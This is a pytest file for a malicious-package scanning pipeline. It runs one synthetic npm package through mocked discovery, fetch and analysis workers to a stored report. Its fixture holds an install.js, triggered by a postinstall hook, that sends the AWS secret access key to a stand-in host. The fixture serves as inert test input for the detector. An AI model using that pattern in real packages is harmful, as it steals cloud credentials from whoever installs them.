"""One package through the queue-driven path, on harmless synthetic bytes.

``scripts/run_synthetic_isolated_e2e`` already covers the batch path a person starts.
This covers the one nobody starts: a discovered name becomes a fetch job, the fetch
job becomes a stored artifact and an analysis job, and the analysis job becomes a
report on disk -- each step through the loop that will be running unattended.

Nothing here reaches a registry and nothing executes a package. Discovery, version
resolution and the fetch transport are all injected, DAST is left out (there is no
sandbox VM in a test), and the archive is a small deterministic fixture written in
memory.
"""

from __future__ import annotations

import hashlib
import io
import json
import zipfile
from datetime import UTC, datetime
from pathlib import Path
from typing import Any
from uuid import uuid4

import pytest
from hyena_collector import CollectorMode, FetchPolicy, FetchResponse
from hyena_contracts import AnalysisReport, Ecosystem, JobType, PackageRef
from hyena_pipeline import LocalArtifactStore
from hyena_worker import collect as collect_module
from hyena_worker.analyze import AnalyzeHandler
from hyena_worker.collect import CollectHandler, ResolvedArtifact
from hyena_worker.loop import ClaimedJob, WorkerLoop, WorkerSettings
from hyena_worker.poller import DiscoveredTarget, Poller
from hyena_worker.poller import enqueue_targets as real_enqueue_targets

FILENAME = "synthetic-safe.zip"
PUBLISHED_AT = datetime(2026, 9, 13, 17, 10, 5, tzinfo=UTC)


def _synthetic_archive() -> bytes:
    """A package that reads a credential and sends it somewhere. Inert as bytes.

    Nothing installs, imports, builds or runs this: SAST reads it as text and DAST is
    not part of this path.
    """

    output = io.BytesIO()
    with zipfile.ZipFile(output, "w") as archive:
        archive.writestr(
            "package/install.js",
            "const https = require('https');\n"
            "https.request('https://sinkhole.invalid', {})"
            ".end(process.env.AWS_SECRET_ACCESS_KEY);\n",
        )
        archive.writestr(
            "package/package.json",
            '{"name":"synthetic-safe","version":"1.0.0",'
            '"scripts":{"postinstall":"node install.js"}}\n',
        )
    return output.getvalue()


class _Resolver:
    """Stands in for DNS without performing a lookup."""

    def resolve(self, hostname: str) -> list[str]:
        del hostname
        return ["93.184.216.34"]


class _Transport:
    """Serves the fixture in memory instead of opening a connection."""

    def __init__(self, contents: bytes) -> None:
        self.contents = contents
        self.opened: list[str] = []

    def open(self, url: str, **kwargs: object) -> FetchResponse:
        del kwargs
        self.opened.append(url)
        return FetchResponse(
            status=200,
            headers={"content-length": str(len(self.contents)), "content-type": "application/zip"},
            chunks=[self.contents[:11], self.contents[11:]],
        )


class _Queue:
    """A queue that keeps rows in memory and behaves like the real one where it counts.

    Two behaviours are load-bearing here: an idempotency key is written once, and a
    claimed job comes back with the input the previous stage wrote.
    """

    def __init__(self) -> None:
        self.rows: list[dict[str, Any]] = []
        self.by_key: dict[str, dict[str, Any]] = {}
        self.finished: list[tuple[str, str | None]] = []

    # Session protocol, enough for `with sessions() as session, session.begin():`
    def __call__(self) -> _Queue:
        return self

    def __enter__(self) -> _Queue:
        return self

    def __exit__(self, *_: object) -> None:
        return None

    def begin(self) -> _Queue:
        return self

    def enqueue(self, **kwargs: Any) -> tuple[object, bool]:
        key = kwargs["idempotency_key"]
        if key in self.by_key:
            return object(), False
        row = {"id": uuid4(), **kwargs}
        self.rows.append(row)
        self.by_key[key] = row
        return object(), True

    def claim(self, job_type: JobType) -> ClaimedJob | None:
        for row in self.rows:
            if row["job_type"] is job_type and row["id"] not in {
                job_id for job_id, _ in self.finished
            }:
                return ClaimedJob(
                    job_id=row["id"],
                    job_type=job_type.value,
                    input_ref=row.get("input_ref"),
                    attempts=1,
                    max_attempts=3,
                )
        return None


class _Source:
    """One claimed job at a time, from the in-memory queue."""

    def __init__(self, queue: _Queue, job_type: JobType) -> None:
        self.queue = queue
        self.job_type = job_type
        self.handed_out: set[Any] = set()

    def claim(self) -> ClaimedJob | None:
        job = self.queue.claim(self.job_type)
        if job is None or job.job_id in self.handed_out:
            return None
        self.handed_out.add(job.job_id)
        return job

    def renew(self, job_id: Any) -> None:
        return None

    def succeed(self, job_id: Any, output_ref: str | None) -> None:
        self.queue.finished.append((job_id, output_ref))

    def fail(self, job_id: Any, error: str, *, permanent: bool = False) -> None:
        raise AssertionError(f"job {job_id} failed: {error}")

    def postpone(self, job_id: Any, reason: str, delay_seconds: float) -> None:
        raise AssertionError(f"unexpected postpone: {reason}")

    def requeue_expired(self) -> int:
        return 0


@pytest.fixture
def workspace(tmp_path: Path) -> Path:
    root = tmp_path / "data" / "queue-e2e"
    root.mkdir(parents=True)
    return root


def test_a_discovered_package_reaches_a_report_through_the_queue(
    workspace: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    contents = _synthetic_archive()
    queue = _Queue()
    monkeypatch.setattr(
        "hyena_worker.poller.enqueue_job", lambda _session, **kwargs: queue.enqueue(**kwargs)
    )
    monkeypatch.setattr(
        collect_module, "enqueue_job", lambda _session, **kwargs: queue.enqueue(**kwargs)
    )
    monkeypatch.setattr(collect_module, "record_artifact", lambda _session, _manifest: True)
    # The fetch policy is read per job, so the keys are set for the duration of the
    # fetch rather than at import time.
    monkeypatch.setattr(
        collect_module.FetchPolicy,
        "from_env",
        classmethod(
            lambda cls: FetchPolicy(
                mode=CollectorMode.ARTIFACT_FETCH,
                fetch_approved=True,
                max_artifact_bytes=1024 * 1024,
            )
        ),
    )

    # 1. Discovery puts one fetch job on the queue.
    class Discovery:
        def poll(self) -> list[DiscoveredTarget]:
            return [
                DiscoveredTarget(
                    ecosystem=Ecosystem.NPM,
                    name="synthetic-safe",
                    version="1.0.0",
                    source_event_id="npm-seq-1",
                    source_position="1",
                    metadata_risk_score=42,
                )
            ]

    enqueued, duplicates = Poller(sessions=queue, source=Discovery()).poll_once()  # type: ignore[arg-type]
    assert (enqueued, duplicates) == (1, 0)
    assert queue.rows[0]["job_type"] is JobType.FETCH
    assert queue.rows[0]["priority"] == 42

    # 2. The collect worker turns that into a stored artifact and an analysis job.
    transport = _Transport(contents)
    store = LocalArtifactStore(workspace / "quarantine", max_artifact_bytes=1024 * 1024)

    def resolver(package: PackageRef) -> ResolvedArtifact:
        assert package.version == "1.0.0", "the queued version is what gets fetched"
        return ResolvedArtifact(
            filename=FILENAME,
            media_type="application/zip",
            download_url=f"https://registry.npmjs.org/synthetic-safe/-/{FILENAME}",
            expected_sha256=hashlib.sha256(contents).hexdigest(),
            expected_size=len(contents),
            published_at=PUBLISHED_AT,
            registry_context={
                "context_version": "hyena-registry-context-v1",
                "ecosystem": "npm",
                "prior_version_count": 0,
                "days_since_first_publish": 0.0,
                "publisher_seen_before": None,
                "install_script_added": None,
            },
        )

    collect_loop = WorkerLoop(
        source=_Source(queue, JobType.FETCH),
        handler=CollectHandler(
            sessions=queue,  # type: ignore[arg-type]
            store=store,
            resolver=resolver,
            address_resolver=_Resolver(),
            transport=transport,
        ),
        settings=WorkerSettings(idle_sleep_seconds=0.001, reap_every_seconds=10.0),
    )
    assert collect_loop.run_forever(max_iterations=1) == 1
    assert transport.opened, "the artifact was actually fetched through the collector"

    analysis_rows = [row for row in queue.rows if row["job_type"] is JobType.PREPARE]
    assert len(analysis_rows) == 1
    # The order discovery chose is carried forward rather than reset.
    assert analysis_rows[0]["priority"] == 42

    # 3. The analysis worker turns it into a report on disk.
    reports_root = workspace / "reports"
    analyze_loop = WorkerLoop(
        source=_Source(queue, JobType.PREPARE),
        handler=AnalyzeHandler(
            prepared_root=workspace / "prepared",
            reports_root=reports_root,
            store=store,
        ),
        settings=WorkerSettings(idle_sleep_seconds=0.001, reap_every_seconds=10.0),
    )
    assert analyze_loop.run_forever(max_iterations=1) == 1

    written = sorted(reports_root.glob("*.json"))
    assert len(written) == 1
    report = AnalysisReport.model_validate_json(written[0].read_text(encoding="utf-8"))
    assert report.artifact.package.name == "synthetic-safe"
    # The registry's publish time rides the queue to the report; the notifier measures
    # time-to-verdict from it.
    assert report.artifact.published_at == PUBLISHED_AT
    # So does what the registry said about the package's history: SAST turns it into
    # evidence, and a first release is recorded as not established.
    history = [s for s in report.sast_signals.signals if s.signal_type == "registry-history"]
    assert len(history) == 1 and history[0].payload["established"] is False
    assert report.artifact.collected_at is not None
    assert report.sast_signals.signals, "SAST read the package it was handed"
    assert report.final_verdict.label is not None


def test_the_report_the_worker_writes_is_the_one_the_viewer_lists(
    workspace: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The daemon and the dashboard have to agree on where a finished report lands.

    They are separate processes sharing a directory, so the file name is the contract
    between them: the viewer indexes by report id, and the worker names the file that.
    """

    contents = _synthetic_archive()
    queue = _Queue()
    monkeypatch.setattr(
        collect_module, "enqueue_job", lambda _session, **kwargs: queue.enqueue(**kwargs)
    )
    reports_root = workspace / "reports"
    store = LocalArtifactStore(workspace / "quarantine", max_artifact_bytes=1024 * 1024)
    reference = store.store_stream(
        analysis_id=uuid4(),
        package=PackageRef(ecosystem=Ecosystem.NPM, name="synthetic-safe", version="1.0.0"),
        filename=FILENAME,
        media_type="application/zip",
        chunks=[contents],
        source_metadata={"fixture": True},
    )
    manifest = _manifest(reference, contents)
    handler = AnalyzeHandler(
        prepared_root=workspace / "prepared", reports_root=reports_root, store=store
    )

    output_ref = handler(
        ClaimedJob(
            job_id=uuid4(),
            job_type="prepare",
            input_ref=manifest.model_dump_json(),
            attempts=1,
            max_attempts=3,
        ),
        lambda: None,
    )

    written = Path(str(output_ref))
    report = json.loads(written.read_text(encoding="utf-8"))
    assert written.name == f"{report['report_id']}.json"


def _manifest(reference: Any, contents: bytes) -> Any:
    from hyena_contracts import ArtifactManifest, ArtifactStatus

    return ArtifactManifest(
        artifact_id=reference.analysis_id,
        source_event_id="npm-seq-1",
        package=PackageRef(ecosystem=Ecosystem.NPM, name="synthetic-safe", version="1.0.0"),
        filename=FILENAME,
        distribution_type="npm-tarball",
        download_url=f"https://registry.npmjs.org/synthetic-safe/-/{FILENAME}",
        size_bytes=len(contents),
        sha256=hashlib.sha256(contents).hexdigest(),
        artifact_reference=reference,
        status=ArtifactStatus.AVAILABLE,
    )


def test_the_poller_does_not_queue_the_same_release_twice(monkeypatch: pytest.MonkeyPatch) -> None:
    """A feed replays, and a replay must not become a second download."""

    queue = _Queue()
    monkeypatch.setattr(
        "hyena_worker.poller.enqueue_job", lambda _session, **kwargs: queue.enqueue(**kwargs)
    )
    target = DiscoveredTarget(
        ecosystem=Ecosystem.NPM,
        name="synthetic-safe",
        version="1.0.0",
        source_event_id="npm-seq-1",
    )

    real_enqueue_targets(queue, [target])  # type: ignore[arg-type]
    enqueued, duplicates = real_enqueue_targets(queue, [target])  # type: ignore[arg-type]

    assert (enqueued, duplicates) == (0, 1)
    assert len(queue.rows) == 1
